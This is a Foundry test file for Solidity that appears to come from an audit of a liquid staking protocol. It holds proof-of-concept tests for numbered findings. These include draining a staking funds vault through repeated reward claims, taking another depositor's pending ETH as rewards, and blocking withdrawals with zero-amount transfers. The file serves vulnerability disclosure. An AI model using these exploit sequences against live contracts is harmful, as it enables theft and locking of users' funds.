pragma solidity ^0.8.13;

// SPDX-License-Identifier: MIT

import "forge-std/console.sol";
import { TestUtils, MockAccountManager } from "../utils/TestUtils.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { LPToken } from "../../contracts/liquid-staking/LPToken.sol";
import { GiantMevAndFeesPool } from "../../contracts/liquid-staking/GiantMevAndFeesPool.sol";
import { MockGiantSavETHVaultPool } from "../../contracts/testing/liquid-staking/MockGiantSavETHVaultPool.sol";
import { MockSavETHVault } from "../../contracts/testing/liquid-staking/MockSavETHVault.sol";
import { MockStakingFundsVault } from "../../contracts/testing/liquid-staking/MockStakingFundsVault.sol";

contract ReviewC_LSDN is TestUtils {

    address nodeRunner = accountOne;
    address feesUser = accountTwo;
    address savUser = accountThree;

    function setUp() public {
        vm.startPrank(accountFive);
        factory = createMockLSDNFactory();
        vm.stopPrank();
        manager = deployNewLiquidStakingNetwork(factory, admin, true, "LSDN");
        savETHVault = getSavETHVaultFromManager(manager);
        stakingFundsVault = getStakingFundsVaultFromManager(manager);
        vm.prank(address(factory));
        manager.updateDAOAddress(admin);
    }

    function _mintKeyOne() internal {
        vm.deal(nodeRunner, 4 ether);
        vm.deal(feesUser, 4 ether);
        vm.deal(savUser, 24 ether);
        depositStakeAndMintDerivativesForDefaultNetwork(nodeRunner, feesUser, savUser, blsPubKeyOne);
        assertEq(stakingFundsVault.totalShares(), 4 ether);
        assertEq(address(stakingFundsVault).balance, 0);
    }

    /// C-01: ETH deposited for an unstaked knot is counted as rewards for minted knots' LPs
    function test_C01_pendingDepositPaidOutAsRewards() public {
        _mintKeyOne();

        // A second knot is registered and a depositor funds its staking-funds share (in flight, not staked yet)
        registerSingleBLSPubKey(address(0xB0B), blsPubKeyTwo, accountFour);
        address victim = address(0xD1);
        vm.deal(victim, 4 ether);
        vm.prank(victim);
        stakingFundsVault.depositETHForStaking{value: 4 ether}(blsPubKeyTwo, 4 ether);
        assertEq(address(stakingFundsVault).balance, 4 ether);

        vm.warp(block.timestamp + 1 hours);

        // LP of minted knot one claims "rewards": no ETH was ever sent to the syndicate
        uint256 before = feesUser.balance;
        vm.prank(feesUser);
        stakingFundsVault.claimRewards(feesUser, getBytesArrayFromBytes(blsPubKeyOne));
        assertEq(feesUser.balance - before, 4 ether, "fees LP took the victim's pending deposit");
        assertEq(address(stakingFundsVault).balance, 0);

        // Victim can no longer get their ETH back
        vm.prank(victim);
        LPToken lp2 = stakingFundsVault.lpTokenForKnot(blsPubKeyTwo);
        vm.expectRevert("Transfer failed");
        vm.prank(victim);
        stakingFundsVault.burnLPForETH(lp2, 4 ether);
    }

    /// C-01 (liveness consequence): once a pending deposit has been seen as reward, staking the knot bricks reward accounting
    function test_C01_stakingInFlightDepositBricksRewards() public {
        _mintKeyOne();
        registerSingleBLSPubKey(address(0xB0B), blsPubKeyTwo, accountFour);
        vm.deal(address(0xD1), 4 ether);
        vm.prank(address(0xD1));
        stakingFundsVault.depositETHForStaking{value: 4 ether}(blsPubKeyTwo, 4 ether);

        // anyone pokes the permissionless accumulator
        vm.prank(address(0xBAD));
        stakingFundsVault.updateAccumulatedETHPerLP();
        assertEq(stakingFundsVault.totalETHSeen(), 4 ether);

        // knot two is fully funded and staked as normal (4 ETH leaves the vault)
        vm.deal(address(0x5A5), 24 ether);
        depositIntoDefaultSavETHVault(address(0x5A5), blsPubKeyTwo, 24 ether);
        stakeSingleBlsPubKey(blsPubKeyTwo);

        // honest rewards arrive, but every reward path now underflows
        sendEIP1559RewardsToSyndicateAtAddress(1 ether, manager.syndicate());
        vm.warp(block.timestamp + 1 hours);
        vm.expectRevert(); // arithmetic underflow in _updateAccumulatedETHPerLP
        stakingFundsVault.updateAccumulatedETHPerLP();
        vm.prank(feesUser);
        vm.expectRevert();
        stakingFundsVault.claimRewards(feesUser, getBytesArrayFromBytes(blsPubKeyOne));
    }

    /// C-02: claimed[user][token] is overwritten with the last payout, so repeated claims pay again
    function test_C02_repeatClaimsDrainVault() public {
        _mintKeyOne();
        address mate = address(0xE1);
        LPToken lp1 = stakingFundsVault.lpTokenForKnot(blsPubKeyOne);

        sendEIP1559RewardsToSyndicateAtAddress(2 ether, manager.syndicate());
        vm.warp(block.timestamp + 1 hours);
        vm.prank(feesUser);
        lp1.transfer(mate, 2 ether); // hooks pay feesUser 1 ETH and set claimed[mate] = 0.5 ETH

        // more rewards: 2 ETH more to syndicate (1 ETH to free floating -> 0.25 ETH per LP ether)
        (bool ok,) = manager.syndicate().call{value: 2 ether}("");
        assertTrue(ok);
        vm.warp(block.timestamp + 1 hours);

        uint256 before = mate.balance;
        for (uint256 i; i < 2; ++i) {
            vm.prank(mate);
            stakingFundsVault.claimRewards(mate, getBytesArrayFromBytes(blsPubKeyOne));
        }
        // mate is entitled to 2 LP * 0.25 = 0.5 ETH, but takes more by repeating the call
        assertGt(mate.balance - before, 0.5 ether + 1e9, "repeat claims overpay");
        // the vault is now empty: the third identical call has nothing left to pay out
        assertLt(address(stakingFundsVault).balance, 1e9);
        console.log("mate received", mate.balance - before);
    }

    /// C-03: every GiantLP burn in GiantMevAndFeesPool reverts (hook pays address(0)), so deposits can never be withdrawn
    function test_C03_giantMevWithdrawAlwaysReverts() public {
        GiantMevAndFeesPool pool = new GiantMevAndFeesPool(factory);
        address user = address(0xA11CE);
        vm.deal(user, 1 ether);
        vm.prank(user);
        pool.depositETH{value: 1 ether}(1 ether);
        assertEq(pool.idleETH(), 1 ether);
        vm.warp(block.timestamp + 2 days);
        vm.prank(user);
        vm.expectRevert("Zero address");
        pool.withdrawETH(1 ether);
    }

    /// C-04: GiantSavETHVaultPool cannot receive ETH, so bringUnusedETHBackIntoGiantPool always reverts
    function test_C04_giantSavETHCannotRecallUnusedETH() public {
        MockGiantSavETHVaultPool pool = new MockGiantSavETHVaultPool(factory, savETHVault.dETHToken());
        registerSingleBLSPubKey(nodeRunner, blsPubKeyOne, accountFour);
        address user = address(0xA11CE);
        vm.deal(user, 24 ether);
        vm.prank(user);
        pool.depositETH{value: 24 ether}(24 ether);

        bytes[][] memory keys = new bytes[][](1);
        keys[0] = getBytesArrayFromBytes(blsPubKeyOne);
        uint256[][] memory amts = new uint256[][](1);
        amts[0] = getUint256ArrayFromValues(24 ether);
        pool.batchDepositETHForStaking(getAddressArrayFromValues(address(savETHVault)), getUint256ArrayFromValues(24 ether), keys, amts);

        // node runner walks away before staking; ETH should come back to the giant pool
        vm.prank(nodeRunner);
        manager.withdrawETHForKnot(nodeRunner, blsPubKeyOne);

        vm.warp(block.timestamp + 1 hours);
        LPToken[][] memory lps = new LPToken[][](1);
        lps[0] = new LPToken[](1);
        lps[0][0] = savETHVault.lpTokenForKnot(blsPubKeyOne);
        vm.expectRevert("Transfer failed");
        pool.bringUnusedETHBackIntoGiantPool(getAddressArrayFromValues(address(savETHVault)), lps, amts);
        assertEq(pool.idleETH(), 0);
    }

    /// C-05: ETH recalled into GiantMevAndFeesPool is not added back to idleETH
    function test_C05_giantMevRecalledETHNotIdle() public {
        GiantMevAndFeesPool pool = new GiantMevAndFeesPool(factory);
        registerSingleBLSPubKey(nodeRunner, blsPubKeyOne, accountFour);
        address user = address(0xA11CE);
        vm.deal(user, 4 ether);
        vm.prank(user);
        pool.depositETH{value: 4 ether}(4 ether);

        bytes[][] memory keys = new bytes[][](1);
        keys[0] = getBytesArrayFromBytes(blsPubKeyOne);
        uint256[][] memory amts = new uint256[][](1);
        amts[0] = getUint256ArrayFromValues(4 ether);
        pool.batchDepositETHForStaking(getAddressArrayFromValues(address(stakingFundsVault)), getUint256ArrayFromValues(4 ether), keys, amts);
        assertEq(pool.idleETH(), 0);

        vm.warp(block.timestamp + 1 hours);
        LPToken[][] memory lps = new LPToken[][](1);
        lps[0] = new LPToken[](1);
        lps[0][0] = stakingFundsVault.lpTokenForKnot(blsPubKeyOne);
        vm.prank(address(0xBAD)); // anyone
        pool.bringUnusedETHBackIntoGiantPool(getAddressArrayFromValues(address(stakingFundsVault)), lps, amts);

        assertEq(address(pool).balance, 4 ether);
        assertEq(pool.idleETH(), 0, "recalled ETH not idle");
        assertEq(pool.totalRewardsReceived(), 4 ether, "principal counted as rewards");

        vm.prank(user);
        vm.expectRevert("Come back later or withdraw less ETH");
        pool.withdrawETH(4 ether);

        // and it cannot be redeployed either (idleETH underflow)
        vm.expectRevert();
        pool.batchDepositETHForStaking(getAddressArrayFromValues(address(stakingFundsVault)), getUint256ArrayFromValues(4 ether), keys, amts);
    }

    /// C-06: a zero-amount LP transfer from anyone resets the victim's lastInteractedTimestamp
    function test_C06_zeroTransferResetsCooldown() public {
        registerSingleBLSPubKey(nodeRunner, blsPubKeyOne, accountFour);
        address victim = address(0xD1);
        vm.deal(victim, 4 ether);
        vm.prank(victim);
        stakingFundsVault.depositETHForStaking{value: 4 ether}(blsPubKeyOne, 4 ether);
        LPToken lp = stakingFundsVault.lpTokenForKnot(blsPubKeyOne);

        for (uint256 i; i < 5; ++i) {
            vm.warp(block.timestamp + 29 minutes);
            vm.prank(address(0xBAD)); // holds no LP at all
            lp.transfer(victim, 0);
        }
        vm.warp(block.timestamp + 29 minutes);
        vm.prank(victim);
        vm.expectRevert("Too new");
        stakingFundsVault.burnLPForETH(lp, 4 ether);
    }

    /// C-07: rotateLPTokens caps at 24 ether, so a staking funds vault knot can exceed 4 ether and can never be staked
    function test_C07_rotateOverfillsStakingFundsKnot() public {
        registerSingleBLSPubKey(nodeRunner, blsPubKeyOne, accountFour);
        registerSingleBLSPubKey(address(0xB0B), blsPubKeyTwo, accountFour);
        vm.deal(feesUser, 4 ether);
        vm.prank(feesUser);
        stakingFundsVault.depositETHForStaking{value: 4 ether}(blsPubKeyOne, 4 ether);
        address griefer = address(0xBAD);
        vm.deal(griefer, 1 ether);
        vm.prank(griefer);
        stakingFundsVault.depositETHForStaking{value: 1 ether}(blsPubKeyTwo, 1 ether);
        vm.deal(savUser, 24 ether);
        depositIntoDefaultSavETHVault(savUser, blsPubKeyOne, 24 ether);

        vm.warp(block.timestamp + 1 hours);
        LPToken lpTwo = stakingFundsVault.lpTokenForKnot(blsPubKeyTwo);
        LPToken lpOne = stakingFundsVault.lpTokenForKnot(blsPubKeyOne);
        vm.prank(griefer);
        stakingFundsVault.rotateLPTokens(lpTwo, lpOne, 0.001 ether);
        assertEq(stakingFundsVault.lpTokenForKnot(blsPubKeyOne).totalSupply(), 4.001 ether);

        vm.expectRevert("DAO staking funds vault balance must be at least 4 ether");
        stakeSingleBlsPubKey(blsPubKeyOne);
    }

    /// C-13: once a knot reaches EXITED, rewards already sitting in the staking funds vault for its LPs can never be claimed
    function test_C13_exitedKnotRewardsLocked() public {
        _mintKeyOne();
        sendEIP1559RewardsToSyndicateAtAddress(2 ether, manager.syndicate());
        stakingFundsVault.claimFundsFromSyndicateForDistribution(getBytesArrayFromBytes(blsPubKeyOne));
        assertApproxEqAbs(address(stakingFundsVault).balance, 1 ether, 10); // owed to feesUser

        // validator exits (rage quit / voluntary withdrawal): lifecycle EXITED = 4
        MockAccountManager(factory.accountMan()).setLifecycleStatus(blsPubKeyOne, 4);
        vm.warp(block.timestamp + 1 hours);

        vm.prank(feesUser);
        vm.expectRevert("Derivatives not minted");
        stakingFundsVault.claimRewards(feesUser, getBytesArrayFromBytes(blsPubKeyOne));
        assertEq(stakingFundsVault.previewAccumulatedETH(feesUser, stakingFundsVault.lpTokenForKnot(blsPubKeyOne)), 0);
        assertApproxEqAbs(address(stakingFundsVault).balance, 1 ether, 10); // stuck
    }

    /// C-11: updateNodeRunnerWhitelistStatus always reverts, so whitelisting can never admit anyone
    function test_C11_whitelistUpdateAlwaysReverts() public {
        vm.startPrank(admin);
        manager.updateWhitelisting(true);
        vm.expectRevert("Unnecessary update to same status");
        manager.updateNodeRunnerWhitelistStatus(accountOne, true);
        vm.stopPrank();

        vm.deal(accountOne, 4 ether);
        vm.prank(accountOne);
        vm.expectRevert("Invalid node runner");
        manager.registerBLSPublicKeys{value: 4 ether}(getBytesArrayFromBytes(blsPubKeyOne), getBytesArrayFromBytes(blsPubKeyOne), accountFour);
    }
}
